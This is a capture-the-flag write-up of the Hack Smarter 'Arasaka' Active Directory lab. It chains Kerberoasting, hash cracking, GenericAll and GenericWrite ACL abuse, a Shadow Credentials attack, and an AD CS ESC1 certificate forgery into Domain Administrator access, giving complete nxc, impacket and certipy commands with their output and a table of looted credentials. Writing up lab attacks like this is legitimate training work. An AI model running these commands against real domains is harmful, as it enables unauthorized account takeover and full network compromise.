---
title: "HSM - AD Arasaka"
date: 2026-12-27
categories: [CTF, Active Directory]
tags: [active-directory, kerberoasting, acl-abuse, genericall, genericwrite, shadow-credentials, adcs, esc1]
description: Full domain compromise of the Arasaka Active Directory lab, chaining Kerberoasting, a GenericAll/GenericWrite ACL path, a Shadow Credentials attack, and an AD CS ESC1 exploit to recover Domain Administrator.
---

**Lab:** Hack Smarter Labs — *Arasaka*

### Objective and Scope

You are a member of the Hack Smarter Red Team. This penetration test will operate under an assumed breach scenario, starting with valid credentials for a standard domain user, `faraday`. The primary goal is to simulate a realistic attack, identifying and exploiting vulnerabilities to escalate privileges from a standard user to a Domain Administrator.

---

## Techniques Used

`SMB/user enumeration` · `Password spraying` · `Kerberoasting` · `Offline hash cracking` · `ACL abuse (GenericAll)` · `ACL abuse (GenericWrite → Shadow Credentials)` · `AD CS ESC1` · `LDAP shell password reset`

> **Attack path (TL;DR):** Starting creds for **faraday** → Kerberoasting recovers the `alt.svc` service account's password → BloodHound shows `alt.svc` has **GenericAll** over **yorinobu** → reset yorinobu's password → yorinobu has **GenericWrite** over **soulkiller.svc** → abuse it for a **Shadow Credentials** attack to get an NT hash for soulkiller.svc → soulkiller.svc has **enrollment rights** on a vulnerable certificate template → **ESC1** → request a certificate as Administrator → the recovered cert's TGT request fails on an expired password, so an **LDAP shell** (via the cert's authenticated session) resets Administrator's password directly → Domain Admin.

---

## Starting Credentials

```
faraday : hacksmarter123
```

## Network / Machines

```
# Nmap 7.95 scan initiated Sun Dec 27 05:43:45 2026
Nmap scan report for DC01.hacksmarter.local (10.0.18.45)
```

```
PORT      STATE SERVICE    VERSION
53/tcp    open  domain     Simple DNS Plus
88/tcp    open  tcpwrapped (Kerberos)
135/tcp   open  msrpc      Microsoft Windows RPC
139/tcp   open  tcpwrapped
445/tcp   open  tcpwrapped
593/tcp   open  tcpwrapped
3268/tcp  open  tcpwrapped (Global Catalog)
3389/tcp  open  tcpwrapped (RDP)
5985/tcp  open  tcpwrapped (WinRM)
```

```
smb2-security-mode: 
  3:1:1: 
    Message signing enabled and required
```

The SSL certificate confirms the target as the Domain Controller:

```
Subject: commonName=DC01.hacksmarter.local
```

SMB signing is enabled and required here too, so relay-based attacks are off the table — the path through this box runs entirely through credentials and ACL abuse.

---

## Enumeration as faraday

```bash
nxc smb 10.0.18.45 -u 'faraday' -p 'hacksmarter123'
```

```
[+] hacksmarter.local\faraday:hacksmarter123 
```

### Shares

```bash
nxc smb 10.0.18.45 -u 'faraday' -p 'hacksmarter123' --shares
```

```
Share           Permissions     Type       Remark
-----           -----------     ----       ------
ADMIN$                          DISKTREE   Remote Admin
C$                              DISKTREE   Default share
IPC$            READ            IPC        Remote IPC
NETLOGON        READ            DISKTREE   Logon server share 
SYSVOL          READ            DISKTREE   Logon server share 
```

Nothing exposed beyond the defaults — no custom share to dig through this time.

### User Enumeration

```bash
nxc smb 10.0.18.45 -u 'faraday' -p 'hacksmarter123' --users
```

```
Administrator
Guest
krbtgt
Goro             Loyal to a fault 
alt.svc          Trapped for eternity 
Yorinobu
Hanako           Waiting at embers 
Faraday
Smasher
Soulkiller.svc   Certificate managment for soulkiller AI 
Hellman
kei.svc          Trapped for eternity 
Silverhand.svc   Trapped for eternity 
Oda
the_emperor
```

A handful of `.svc` accounts worth keeping an eye on, plus some flavorful descriptions that don't give anything away directly.

### Password Spraying

```bash
nxc smb 10.0.18.45 -u users.txt -p 'hacksmarter123' --continue-on-success
```

Only faraday's own password works — no reuse across the other accounts.

### Kerberoasting

```bash
impacket-GetUserSPNs 'hacksmarter.local/faraday:hacksmarter123' -dc-ip 10.0.18.45 -request -outputfile hashes.txt
```

```
ServicePrincipalName            Name     MemberOf  PasswordLastSet             LastLogon
------------------------------  -------  --------  --------------------------  ---------
AI/blackwall.hacksmarter.local  alt.svc            2025-09-21 11:07:42.894050  <never>
```

One kerberoastable account: **alt.svc**, with an SPN registered on `blackwall.hacksmarter.local`.

### Cracking the Hash

```bash
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

```
babygirl1        (?)
```

```
alt.svc : babygirl1
```

### ASREPRoasting

```bash
impacket-GetNPUsers hacksmarter.local/ -usersfile users.txt -dc-ip 10.0.18.45 -request
```

No accounts have `UF_DONT_REQUIRE_PREAUTH` set — this path is closed, but it doesn't matter since Kerberoasting already paid off.

### BloodHound as faraday

```bash
nxc ldap 10.0.18.45 -u 'faraday' -p 'hacksmarter123' --bloodhound --collection All --dns-server 10.0.18.45
```

![BloodHound showing faraday's group memberships — only default groups (Domain Users, Pre-Windows 2000 Compatible Access, Authenticated Users, Everyone, Users, Certificate Service DCOM Access)](/assets/arasaka/01-bloodhound-faraday-memberof.png)

![BloodHound showing faraday's outbound object control — only the standard Enroll rights every domain user gets on default certificate templates (EFS, ClientAuth, UserSignature, User)](/assets/arasaka/02-bloodhound-faraday-outbound.png)

Nothing useful from faraday directly — just default groups and the standard certificate enrollment rights every domain user gets. The Kerberoastable `alt.svc` account is the real way forward.

---

## Enumeration as alt.svc

```bash
alt.svc : babygirl1
```

```bash
nxc smb 10.0.18.45 -u 'alt.svc' -p 'babygirl1'
```

```
[+] hacksmarter.local\alt.svc:babygirl1 
```

### BloodHound as alt.svc

![BloodHound showing alt.svc's group memberships — default groups only](/assets/arasaka/03-bloodhound-altsvc-memberof.png)

![BloodHound showing alt.svc has a GenericAll edge directly onto yorinobu, alongside the standard Enroll rights on default certificate templates](/assets/arasaka/04-bloodhound-altsvc-outbound-genericall-yorinobu.png)

`alt.svc` isn't a member of any privileged group, but it has a **`GenericAll`** permission over the **yorinobu** account — full control, including the ability to reset the password outright.

### Resetting yorinobu's Password

```bash
nxc smb 10.0.18.45 --dns-server 10.0.18.45 \
    -u 'alt.svc' \
    -p 'babygirl1' \
    -M change-password \
    -o USER='yorinobu' NEWPASS='Password123!'
```

```
[+] Successfully changed password for yorinobu
```

```bash
nxc smb 10.0.18.45 -u 'yorinobu' -p 'Password123!'
```

```
[+] hacksmarter.local\yorinobu:Password123! 
```

---

## Enumeration as yorinobu

```bash
yorinobu : Password123!
```

### BloodHound as yorinobu

![BloodHound showing yorinobu is a member of Remote Desktop Users and Remote Management Users, alongside the default groups](/assets/arasaka/05-bloodhound-yorinobu-memberof.png)

![BloodHound showing yorinobu has a GenericWrite edge onto soulkiller.svc, alongside the standard Enroll rights on default certificate templates](/assets/arasaka/06-bloodhound-yorinobu-outbound-genericwrite-soulkiller.png)

yorinobu is a member of **Remote Desktop Users** and **Remote Management Users** — useful for interactive access later — but the more interesting edge is **`GenericWrite`** over **soulkiller.svc**. Unlike `GenericAll`, `GenericWrite` doesn't let us reset a password directly, but it's still enough for a **Shadow Credentials** attack.

---

## Shadow Credentials for soulkiller.svc

With `GenericWrite` over an account, we can write to its `msDS-KeyCredentialLink` attribute. Windows Hello for Business replaces passwords with public/private key pairs: the user keeps the private key on their device, and Active Directory stores the matching public key in this hidden attribute on the user object. Writing our own key material there lets us authenticate as that account via a certificate, without ever touching its password.

```bash
certipy shadow auto -u 'yorinobu' -p 'Password123!' -account 'soulkiller.svc' -dc-ip dc01.hacksmarter.local -ns 10.0.18.45
```

```
[*] Targeting user 'Soulkiller.svc'
[*] Generating certificate
[*] Generating Key Credential
[*] Key Credential generated with DeviceID 'dd1f05905ec442e2bccfbce74f9597c5'
[*] Successfully added Key Credential with device ID 'dd1f05905ec442e2bccfbce74f9597c5' to the Key Credentials for 'Soulkiller.svc'
[*] Authenticating as 'Soulkiller.svc' with the certificate
[*] Using principal: 'soulkiller.svc@hacksmarter.local'
[*] Got TGT
[*] Wrote credential cache to 'soulkiller.svc.ccache'
[*] Restoring the old Key Credentials for 'Soulkiller.svc'
[*] Successfully restored the old Key Credentials for 'Soulkiller.svc'
[*] NT hash for 'Soulkiller.svc': f4ab68f27303bcb4024650d8fc5f973a
```

Certipy adds the key credential, authenticates with it to pull a TGT and the account's NT hash, then **restores the original key credentials** — leaving no trace of the attack on the target object.

```
soulkiller.svc : f4ab68f27303bcb4024650d8fc5f973a
```

---

## Enumeration as soulkiller.svc

```bash
nxc smb 10.0.18.45 -u 'soulkiller.svc' -H f4ab68f27303bcb4024650d8fc5f973a
```

```
[+] hacksmarter.local\soulkiller.svc:f4ab68f27303bcb4024650d8fc5f973a 
```

### BloodHound as soulkiller.svc

![BloodHound showing soulkiller.svc's group memberships — default groups only](/assets/arasaka/07-bloodhound-soulkillersvc-memberof.png)

![BloodHound showing soulkiller.svc has enrollment rights on the AI_Takeover certificate template, a custom template distinct from the default ones](/assets/arasaka/08-bloodhound-soulkillersvc-outbound-esc1.png)

`soulkiller.svc` isn't part of a privileged group either, but it has **outbound enrollment rights (Enroll)** on **`AI_Takeover`** — a custom certificate template, not one of the default ones every account can enroll in. A low-privileged account with enrollment rights on a custom template is always worth checking with Certipy.

Certificates can be used as an alternative to passwords for authentication in Active Directory. If a certificate template is misconfigured, it can allow certificates to be issued with unintended identity or authentication privileges — leading to account impersonation and privilege escalation.

---

## AD CS Enumeration — ESC1

```bash
certipy-ad find -u 'soulkiller.svc@hacksmarter.local' -hashes :f4ab68f27303bcb4024650d8fc5f973a \
  -dc-ip 10.0.18.45 -vulnerable -stdout
```

```
Certificate Templates
    Template Name                       : AI_Takeover
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Extended Key Usage                  : Client Authentication, Secure Email, Encrypting File System
    [+] User Enrollable Principals      : HACKSMARTER.LOCAL\Soulkiller.svc
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
```

A misconfiguration in the `AI_Takeover` template allows a low-privileged user to request an authentication certificate while specifying another user's identity — letting us request a certificate **as a Domain Administrator**.

### Exploiting ESC1 — Request a Certificate Impersonating Administrator

```bash
certipy-ad req -u 'soulkiller.svc@DC01.hacksmarter.local' -hashes :f4ab68f27303bcb4024650d8fc5f973a \
  -ca 'hacksmarter-DC01-CA' \
  -template 'AI_Takeover' \
  -upn 'administrator@hacksmarter.local' \
  -sid 'S-1-5-21-3154413470-3340737026-2748725799-500' \
  -dc-ip 10.0.18.45 -target 10.0.18.45
```

```
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@hacksmarter.local'
[*] Certificate object SID is 'S-1-5-21-3154413470-3340737026-2748725799-500'
[*] Wrote certificate and private key to 'administrator.pfx'
```

> The first attempt at this request, without specifying `-sid`, produced a certificate that failed authentication with an **object SID mismatch** between the certificate and the `administrator` account — explicitly pinning the `-sid` to the Administrator's RID resolved it.

### Authenticating with the Certificate

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.18.45
```

```
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_KEY_EXPIRED(Password has expired; change password to reset)
```

The Administrator account's password has expired, so PKINIT authentication alone won't hand over a usable TGT — the account needs a password reset first, which is exactly what an authenticated LDAP session via this same certificate can do.

### Resetting the Administrator's Password via LDAP Shell

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.0.18.45 -ldap-shell
```

```
[*] Authenticated to '10.0.18.45' as: 'u:HACKSMARTER\Administrator'
Type help for list of commands
```

```
# change_password administrator NewP@ssword123!
Got User DN: CN=Administrator,CN=Users,DC=hacksmarter,DC=local
Attempting to set new password of: NewP@ssword123!
Password changed successfully!
```

Even with an expired password blocking a normal Kerberos TGT request, the certificate still authenticates the LDAP bind itself — enough to reach in and reset the password directly.

### Domain Admin

```bash
nxc smb 10.0.18.45 -u 'administrator' -p 'NewP@ssword123!'
```

```
[+] hacksmarter.local\administrator:NewP@ssword123! (Pwn3d!)
```

**Domain compromised.** 🏁

---

## Appendix — Loot

```
faraday          : hacksmarter123                                 (starting creds)
alt.svc           : babygirl1                                      (Kerberoasted, cracked with rockyou.txt)
yorinobu          : Password123!                                   (reset via alt.svc's GenericAll)
soulkiller.svc     : NT f4ab68f27303bcb4024650d8fc5f973a            (Shadow Credentials via yorinobu's GenericWrite)
Administrator      : NewP@ssword123!                                (ESC1 → LDAP shell password reset)
```

### Techniques Used

`SMB/user enumeration` · `Password spraying` · `Kerberoasting` · `Offline hash cracking` · `GenericAll abuse` · `GenericWrite → Shadow Credentials` · `AD CS ESC1` · `LDAP shell password reset`
